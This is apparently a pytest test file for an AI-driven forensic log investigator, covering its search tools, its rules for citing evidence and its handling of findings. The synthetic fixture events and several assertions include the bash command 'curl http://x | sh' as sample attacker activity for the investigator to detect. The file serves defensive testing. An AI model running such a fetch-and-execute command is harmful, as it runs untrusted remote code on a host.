# Copyright 2026 Kiddaland ehf. All rights reserved.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Tests for the agentic sub-question worker (Step 6b)."""

import json

import pytest

from evals.engine.backend import InMemoryBackend
from ghost_investigator import config as inv_config
from ghost_investigator import evidence
from ghost_investigator.agentic import toolbox
from ghost_investigator.agentic import worker
from ghost_investigator.graph.state import GraphState
from ghost_investigator.sigs.common_models import (
    EvidenceBasis,
    FindingStatus,
    HypothesisStance,
)
from ghost_investigator.sigs.decomposition import SubQuestion

_EVENTS = [
    {'_id': 'a1', 'datetime': '2026-01-01T10:00:00',
     'data_type': 'syslog:ssh:login', 'message': 'Accepted password for deploy',
     'username': 'deploy', 'address': '203.0.113.77'},
    {'_id': 'a2', 'datetime': '2026-01-01T10:01:00',
     'data_type': 'bash:history:command', 'message': 'curl http://x | sh',
     'username': 'deploy'},
    {'_id': 'a3', 'datetime': '2026-01-01T11:00:00',
     'data_type': 'syslog:ssh:login', 'message': 'Failed password for root',
     'username': 'root', 'address': '203.0.113.77'},
]


def _q(**expr):
    return json.dumps(expr)


@pytest.fixture(name='box')
def fixture_box():
    return toolbox.WorkerToolbox(
        InMemoryBackend(_EVENTS), evidence.RefLedger(),
        schema_fields=['message', 'username', 'address', 'data_type'],
        schema_data_types=['syslog:ssh:login', 'bash:history:command'],
        caps=toolbox.Caps(max_queries=3, rows_per_search=2),
    )


class TestSearch:

    def test_hits_listed_with_refs_and_marked(self, box):
        text = box.search(_q(eq={'field': 'username', 'value': 'deploy'}))
        assert text.startswith('2 events matched')
        assert 'memory/a1 > ' in text
        # pylint: disable-next=protected-access
        assert ('memory', 'a2') in box._ledger

    def test_rows_capped(self, box):
        text = box.search(_q(matchall={}))
        assert '3 events matched; showing 2' in text

    def test_zero_hits_suggests_coverage_and_fields(self, box):
        text = box.search(_q(eq={'field': 'usernme', 'value': 'nobody'}))
        assert text.startswith('0 events matched')
        assert 'coverage()' in text
        assert '`username`' in text

    def test_invalid_query_rejected_without_spending(self, box):
        text = box.search('not json')
        assert text.startswith('Query rejected')
        assert box.queries == 0

    def test_budget(self, box):
        for _ in range(3):
            box.search(_q(matchall={}))
        assert box.search(_q(matchall={})).startswith('BUDGET EXHAUSTED')
        assert box.aggregate('count_by', 'username').startswith('BUDGET')


class TestOtherTools:

    def test_aggregate_count_by(self, box):
        text = box.aggregate('count_by', 'username')
        assert 'username | count' in text
        assert '> deploy | 2' in text

    def test_aggregate_bad_kind(self, box):
        assert 'Unknown kind' in box.aggregate('sum', 'x')
        assert box.queries == 0

    def test_field_stats(self, box):
        text = box.field_stats('address')
        assert 'address: 1 distinct values' in text

    def test_fetch_only_seen_refs(self, box):
        assert 'None of those refs' in box.fetch_events(['memory/a1'])
        box.search(_q(eq={'field': 'username', 'value': 'deploy'}))
        text = box.fetch_events(['memory/a2', 'memory/zz'])
        assert 'curl http://x | sh' in text
        assert 'memory/zz' not in text

    def test_coverage_records_presence(self, box):
        text = box.coverage(['syslog:ssh:login', 'windows:evtx:record'])
        assert 'syslog:ssh:login: present, 2 events' in text
        assert 'windows:evtx:record: ABSENT' in text
        assert box.coverage_seen['syslog:ssh:login'].present


class TestRecordFinding:

    def test_observed_quotes_stored_row_not_model_text(self, box):
        box.search(_q(eq={'field': 'username', 'value': 'deploy'}))
        note = box.record_finding(
            'answered', 'observed', 'deploy ran curl|sh',
            cited_events=['memory/a2', 'memory/a1:address', 'memory/bogus'],
        )
        assert 'observed, 2 cited' in note
        assert 'dropped' in note
        (finding,) = box.findings
        assert [(l.event_id, l.field, l.value) for l in finding.evidence] == [
            ('a2', 'message', 'curl http://x | sh'),
            ('a1', 'address', '203.0.113.77'),
        ]

    def test_stance_parsed_and_defaults_to_unclear(self, box):
        box.record_finding('answered', 'inferred', 's', stance='Refutes')
        box.record_finding('answered', 'inferred', 's', stance='maybe')
        box.record_finding('answered', 'inferred', 's')
        assert [f.stance for f in box.findings] == [
            HypothesisStance.REFUTES, HypothesisStance.UNCLEAR,
            HypothesisStance.UNCLEAR,
        ]

    def test_observed_without_citation_lowered(self, box):
        note = box.record_finding('answered', 'observed', 's')
        assert 'lowered to inferred' in note
        assert box.findings[0].basis == EvidenceBasis.INFERRED

    def test_absence_must_name_checked_sources(self, box):
        note = box.record_finding('negative', 'absent_in_covered_source', 's')
        assert note.startswith('Not recorded yet')
        assert 'absent_data_types' in note
        # Asked once; the repeat is recorded, but not as an absence.
        box.record_finding('negative', 'absent_in_covered_source', 's')
        assert box.findings[-1].basis == EvidenceBasis.NOT_TESTED

    def test_absence_in_covered_source(self, box):
        box.coverage(['syslog:ssh:login'])
        for value in ('x', 'y'):
            box.search(_q(eq={'field': 'username', 'value': value}))
        box.record_finding(
            'negative', 'absent_in_covered_source', 's',
            absent_data_types=['syslog:ssh:login'],
        )
        assert box.findings[-1].basis == (
            EvidenceBasis.ABSENT_IN_COVERED_SOURCE)
        assert box.findings[-1].status == FindingStatus.NEGATIVE

    def test_other_present_source_does_not_cover(self, box):
        # The negative_evidence case: Security logs are present, but
        # the source that would show a download was never collected.
        box.coverage(['syslog:ssh:login', 'browser:history'])
        for value in ('x', 'y'):
            box.search(_q(eq={'field': 'username', 'value': value}))
        note = box.record_finding(
            'negative', 'absent_in_covered_source', 'no download',
            absent_data_types=['browser:history', 'syslog:ssh:login'],
        )
        assert 'Not collected: browser:history' in note
        assert box.findings[-1].basis == EvidenceBasis.NOT_TESTED
        assert box.findings[-1].status == FindingStatus.INSUFFICIENT_DATA

    def test_web_absence_needs_web_source(self, box):
        # The negative_evidence miss: a download "absence" resting on
        # process logs alone is a collection gap.
        box.coverage(['syslog:ssh:login'])
        for value in ('x', 'y'):
            box.search(_q(eq={'field': 'username', 'value': value}))
        args = ('negative', 'absent_in_covered_source',
                'no browser download by alice')
        note = box.record_finding(
            *args, absent_data_types=['syslog:ssh:login'])
        assert 'browser history or proxy' in note
        assert not box.findings
        note = box.record_finding(
            *args, absent_data_types=['syslog:ssh:login'])
        assert 'Not collected: browser or proxy history' in note
        assert box.findings[-1].status == FindingStatus.INSUFFICIENT_DATA

    def test_cited_account_creation_suggests_group_check(self):
        # rdp_bruteforce_chain: workers found the 4720 but not the
        # 4732 group add that followed.
        from ghost_investigator.forensic_knowledge import (
            QueryTemplateLibrary,
        )
        event = {'_id': 'c1', 'datetime': '2026-05-03T02:16:00',
                 'data_type': 'windows:evtx:record',
                 'event_identifier': 4720,
                 'message': 'A user account was created: support_svc'}
        box = toolbox.WorkerToolbox(
            InMemoryBackend([event]), evidence.RefLedger(),
            template_library=QueryTemplateLibrary(),
        )
        box.search(_q(eq={'field': 'event_identifier', 'value': 4720}))
        args = ('answered', 'observed', 'support_svc created')
        note = box.record_finding(*args, cited_events=['memory/c1'])
        assert 'account_added_to_group' in note
        # Suggested once per worker.
        note = box.record_finding(*args, cited_events=['memory/c1'])
        assert 'account_added_to_group' not in note

    def test_unchecked_source_refused_once(self, box):
        note = box.record_finding(
            'negative', 'absent_in_covered_source', 's',
            absent_data_types=['browser:history'],
        )
        assert 'Unchecked: browser:history' in note
        assert not box.findings

    def test_tentative_negative_needs_one_recheck(self, box):
        box.coverage(['syslog:ssh:login'])
        box.search(_q(eq={'field': 'username', 'value': 'mallory'}))
        note = box.record_finding('negative', 'absent_in_covered_source',
                                  'no mallory',
                                  absent_data_types=['syslog:ssh:login'])
        assert note.startswith('Not recorded yet')
        assert 're-check' in note
        assert not box.findings
        # Repeating the same query is not a re-check, but the harness
        # asks only once.
        note = box.record_finding('negative', 'absent_in_covered_source',
                                  'no mallory',
                                  absent_data_types=['syslog:ssh:login'])
        assert note.startswith('Recorded')
        assert box.findings[-1].basis == (
            EvidenceBasis.ABSENT_IN_COVERED_SOURCE)

    def test_prior_queries_shared_across_workers(self):
        run_log = []
        first = toolbox.WorkerToolbox(
            InMemoryBackend(_EVENTS), evidence.RefLedger(),
            run_log=run_log, sub_question='who logged in?')
        first.search(_q(eq={'field': 'username', 'value': 'deploy'}))
        first.search(_q(eq={'field': 'username', 'value': 'nobody'}))
        second = toolbox.WorkerToolbox(
            InMemoryBackend(_EVENTS), evidence.RefLedger(),
            run_log=run_log)
        text = second.prior_queries('nobody')
        assert '0 hits' in text and 'deploy' not in text
        assert '2 hits; first: Accepted password' in second.prior_queries()
        assert second.prior_queries('zzz') == 'No matching queries yet.'

    def test_bad_enum(self, box):
        assert 'status must be one of' in box.record_finding('yes', 'x', 's')
        assert not box.findings

    def test_parse_ref(self):
        ref, field = toolbox.parse_ref('[idx/abc:message]')
        assert (ref.collection, ref.event_id, field) == ('idx', 'abc',
                                                         'message')
        assert toolbox.parse_ref('nope') is None


class TestMerge:

    def _rec(self, basis, summary, ids=(), derived=()):
        return toolbox.RecordedFinding(
            status=FindingStatus.ANSWERED, basis=basis, summary=summary,
            evidence=[evidence.EvidenceLine(
                collection='c', event_id=i, field='f', value='v')
                for i in ids],
            derived_from=list(derived), claimed_basis=basis,
        )

    def test_strongest_basis_wins_and_lines_union(self):
        status, basis, text, lines, derived = worker.merge_findings('q', [
            self._rec(EvidenceBasis.INFERRED, 'guess', derived=['F1']),
            self._rec(EvidenceBasis.OBSERVED, 'seen', ids=['1', '2']),
            self._rec(EvidenceBasis.INFERRED, 'later', ids=['2', '3']),
        ], '')
        assert basis == EvidenceBasis.OBSERVED
        assert status == FindingStatus.ANSWERED
        assert text.splitlines()[0] == 'seen'
        assert [l.event_id for l in lines] == ['1', '2', '3']
        assert derived == ['F1']

    def test_known_findings_put_parents_first(self, monkeypatch):
        monkeypatch.setattr(worker, '_MAX_KNOWN_FINDINGS', 2)
        findings = [
            worker.SubQuestionFinding(
                sub_question='q{0:d}'.format(n),
                finding_id='F{0:d}'.format(n),
                status=FindingStatus.ANSWERED, evidence_summary='s',
                confidence=0.5,
            )
            for n in range(1, 5)
        ]
        text = worker.known_findings_text(findings, ['F1'])
        ids = [line.split(' ')[0] for line in text.splitlines()
               if line.startswith('F')]
        assert ids == ['F1', 'F4']

    def test_nothing_recorded(self):
        status, basis, text, _, _ = worker.merge_findings('q', [], 'ran out')
        assert (status, basis, text) == (
            FindingStatus.UNANSWERED, EvidenceBasis.NOT_TESTED, 'ran out')


def _config():
    return inv_config.InvestigatorConfig(
        default_model=inv_config.ModelConfig(provider='test', model='model'),
        investigation=inv_config.InvestigationConfig(),
    )


class _ScriptedWorker:
    """Stands in for the tool loop: calls tools in a fixed order."""

    def __init__(self, tools, script):
        self.tools = {t.__name__: t for t in tools}
        self.script = script
        self.inputs = None

    def __call__(self, **inputs):
        from ghost_investigator import llm_runtime
        self.inputs = inputs
        for name, kwargs in self.script:
            self.tools[name](**kwargs)
        return llm_runtime.Prediction(
            summary='done', termination_reason='submit',
        )


def _runner(script, audit=None, created=None):
    def factory(tools):
        scripted = _ScriptedWorker(tools, script)
        if created is not None:
            created.append(scripted)
        return scripted

    return worker.AgenticSubQuestionRunner(
        backend=InMemoryBackend(_EVENTS), config=_config(),
        audit_logger=audit, lm=object(), react_factory=factory,
    )


def _sub_q():
    return SubQuestion(
        question='Did deploy run a downloaded script?',
        hypothesis='deploy piped curl to sh', data_requirements='bash',
        priority=1,
    )


class TestRunner:

    def test_run_builds_cited_finding(self):
        calls = []
        created = []
        runner = _runner([
            ('search', {'query': _q(eq={'field': 'username',
                                        'value': 'deploy'})}),
            ('record_finding', {
                'status': 'answered', 'basis': 'observed',
                'summary': 'deploy ran curl|sh', 'derived_from': ['F9'],
                'cited_events': ['memory/a2']}),
            ('note_lead', {'entity': '203.0.113.77', 'why': 'source IP'}),
        ], audit=lambda *a: calls.append(a), created=created)
        state = GraphState(question='What happened?', sketch_id=1)
        runner.run(state, _sub_q())
        (finding,) = state.findings
        assert finding.finding_id == 'F1'
        assert finding.basis == EvidenceBasis.OBSERVED
        assert finding.status == FindingStatus.ANSWERED
        assert finding.confidence == pytest.approx(0.7)
        assert finding.derived_from == []  # F9 does not exist.
        assert '> curl http://x | sh' in finding.evidence_summary
        assert 'Leads for follow-up' in finding.evidence_summary
        assert finding.attempted_queries[0].endswith('(2 hits)')
        assert len(state.queries_executed) == 1
        (audit,) = [c for c in calls if c[0] == 'agentic_worker']
        assert audit[3]['basis'] == 'observed'
        assert audit[3]['leads'] == 1
        assert created[0].inputs['known_findings'] == '(none yet)'
        assert created[0].inputs['dialect_reference']

    def test_finding_entities_reach_identity_map(self):
        runner = _runner([
            ('search', {'query': _q(eq={'field': 'username',
                                        'value': 'deploy'})}),
            ('record_finding', {
                'status': 'answered', 'basis': 'observed',
                'summary': 'CORP\\deploy ran curl|sh',
                'cited_events': ['memory/a2']}),
        ])
        state = GraphState(question='What happened?', sketch_id=1)
        runner.run(state, _sub_q())
        users = [e.canonical for e in state.entities_discovered
                 if e.entity_type == 'user']
        assert users == ['deploy']

    def test_worker_exception_keeps_recorded_findings(self):
        def factory(tools):
            by_name = {t.__name__: t for t in tools}

            def run(**_):
                by_name['search'](query=_q(matchall={}))
                by_name['record_finding'](
                    status='partial', basis='observed', summary='so far',
                    cited_events=['memory/a1'])
                raise RuntimeError('provider down')
            return run

        runner = worker.AgenticSubQuestionRunner(
            backend=InMemoryBackend(_EVENTS), config=_config(),
            lm=object(), react_factory=factory,
        )
        state = GraphState(question='q', sketch_id=1)
        runner.run(state, _sub_q())
        (finding,) = state.findings
        assert finding.status == FindingStatus.PARTIAL
        assert finding.basis == EvidenceBasis.OBSERVED

    def test_nothing_recorded_is_not_tested(self):
        state = GraphState(question='q', sketch_id=1)
        _runner([]).run(state, _sub_q())
        (finding,) = state.findings
        assert finding.basis == EvidenceBasis.NOT_TESTED
        assert finding.status == FindingStatus.UNANSWERED

    def test_settlement_records_when_worker_did_not(self):
        import json
        from ghost_investigator import llm_runtime

        class _StubLM(llm_runtime.LLMClient):
            def complete(self, messages, **kwargs):
                del messages, kwargs
                return llm_runtime.LLMResponse(content=json.dumps({
                    'status': 'answered', 'basis': 'observed',
                    'summary': 'deploy ran curl|sh', 'stance': 'supports',
                    'cited_events': ['memory/a2', 'memory/unseen'],
                    'absent_data_types': [],
                }))

        calls = []
        lm = _StubLM('openai/test')
        runner = worker.AgenticSubQuestionRunner(
            backend=InMemoryBackend(_EVENTS), config=_config(),
            audit_logger=lambda *a: calls.append(a), lm=lm,
            react_factory=lambda tools: _ScriptedWorker(tools, [
                ('search', {'query': _q(eq={'field': 'username',
                                            'value': 'deploy'})}),
            ]),
        )
        state = GraphState(question='q', sketch_id=1)
        runner.run(state, _sub_q())
        (finding,) = state.findings
        assert finding.basis == EvidenceBasis.OBSERVED
        assert [l.event_id for l in finding.evidence] == ['a2']
        assert finding.stance == HypothesisStance.SUPPORTS
        (audit,) = [c for c in calls if c[0] == 'agentic_worker']
        assert audit[3]['termination'] == 'settled_submit'

    def test_failed_settlement_keeps_fallback(self):
        state = GraphState(question='q', sketch_id=1)
        _runner([('search', {'query': _q(matchall={})})]).run(
            state, _sub_q())
        (finding,) = state.findings
        assert finding.status == FindingStatus.UNANSWERED
        assert finding.basis == EvidenceBasis.NOT_TESTED

    def test_known_findings_listed_by_id(self):
        created = []
        state = GraphState(question='q', sketch_id=1)
        _runner([]).run(state, _sub_q())
        _runner([], created=created).run(state, _sub_q())
        assert created[0].inputs['known_findings'].startswith(
            'F1 [unanswered/not_tested]')

    def test_default_react_has_tools_and_clause(self):
        from ghost_investigator import llm_runtime
        tools = toolbox.WorkerToolbox(
            InMemoryBackend([]), evidence.RefLedger()).tools()
        assert {'search', 'record_finding'} <= {t.__name__ for t in tools}
        caller = llm_runtime.StructuredCaller(worker.InvestigateSubQuestion)
        assert 'evidence copied from logs' in caller.instructions


class TestTagCitedEvidence:

    def _finding(self, sub_question, basis, ids, finding_id='F1'):
        return worker.SubQuestionFinding(
            sub_question=sub_question, status=FindingStatus.ANSWERED,
            evidence_summary='s', confidence=0.8, basis=basis,
            finding_id=finding_id,
            evidence=[evidence.EvidenceLine(
                collection='memory', event_id=i, field='message', value='v')
                for i in ids],
        )

    def test_tags_only_cited_events_of_grounded_observed(self):
        backend = InMemoryBackend(_EVENTS)
        findings = [
            self._finding('q1', EvidenceBasis.OBSERVED, ['a2']),
            self._finding('q2', EvidenceBasis.OBSERVED, ['a1'], 'F2'),
            self._finding('q3', EvidenceBasis.INFERRED, ['a3'], 'F3'),
        ]
        count = worker.tag_cited_evidence(findings, backend, {'q1', 'q3'})
        assert count == 1
        tags = {e['_id']: e['tag'] for e in backend.events}
        assert tags == {'a1': [], 'a2': ['ai-inv-evidence', 'ai-inv-f1'],
                        'a3': []}

    def test_no_verification_tags_every_observed(self):
        backend = InMemoryBackend(_EVENTS)
        findings = [
            self._finding('q1', EvidenceBasis.OBSERVED, ['a2', 'a2']),
            self._finding('q2', EvidenceBasis.OBSERVED, ['a1'], 'F2'),
        ]
        assert worker.tag_cited_evidence(findings, backend, None) == 2

    def test_collect_epistemic_details_deduplicates_across_findings(self):
        rec1 = toolbox.RecordedFinding(
            status=FindingStatus.ANSWERED,
            basis=EvidenceBasis.OBSERVED,
            summary='s1',
            evidence=[],
            derived_from=[],
            claimed_basis=EvidenceBasis.OBSERVED,
            observed_facts=['fact A'],
            inferred_claims=['infer 1'],
            caveats=['no memory dump'],
        )
        rec2 = toolbox.RecordedFinding(
            status=FindingStatus.ANSWERED,
            basis=EvidenceBasis.OBSERVED,
            summary='s2',
            evidence=[],
            derived_from=[],
            claimed_basis=EvidenceBasis.OBSERVED,
            observed_facts=['fact A', 'fact B'],
            inferred_claims=['infer 1', 'infer 2'],
            caveats=['no memory dump', 'opaque C2 payload'],
        )
        obs, inf, cav = worker._collect_epistemic_details([rec1, rec2])
        assert obs == ['fact A', 'fact B']
        assert inf == ['infer 1', 'infer 2']
        assert cav == ['no memory dump', 'opaque C2 payload']
